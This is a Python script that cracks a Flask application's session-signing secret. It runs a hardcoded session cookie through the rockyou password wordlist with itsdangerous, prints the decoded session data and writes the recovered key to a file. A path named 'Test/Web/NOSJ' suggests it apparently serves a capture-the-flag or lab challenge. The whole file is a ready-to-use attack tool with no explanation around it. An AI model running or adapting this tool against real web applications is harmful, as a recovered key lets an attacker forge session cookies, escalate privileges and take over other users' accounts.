import gzip
import sys
from flask.json.tag import TaggedJSONSerializer
from itsdangerous import URLSafeTimedSerializer, BadSignature

cookie_str = "eyJyb2xlIjoiYnV5ZXIiLCJ1c2VyIjoiYl92ZG10d3AifQ.apkwIw.b3yzo3Fe3YV5J39yQ9I_4XBXlgE"

wordlist_gz = "/usr/share/wordlists/rockyou.txt.gz"

print("[*] Cracking Flask secret key using rockyou.txt.gz...")

count = 0
with gzip.open(wordlist_gz, "rt", encoding="latin-1") as f:
    for line in f:
        k = line.strip()
        count += 1
        if count % 500000 == 0:
            print(f"[*] Tested {count} keys...")
        try:
            s = URLSafeTimedSerializer(
                secret_key=k,
                salt='cookie-session',
                serializer=TaggedJSONSerializer(),
                signer_kwargs={'key_derivation': 'hmac', 'digest_method': 'sha1'}
            )
            data = s.loads(cookie_str)
            print(f"\n[+] SUCCESS! SECRET KEY FOUND: {repr(k)}")
            print(f"[+] Decoded session data: {data}")
            with open("Test/Web/NOSJ/secret_key.txt", "w") as out:
                out.write(k)
            sys.exit(0)
        except BadSignature:
            pass
        except Exception:
            pass

print("[-] Finished wordlist without finding secret key.")
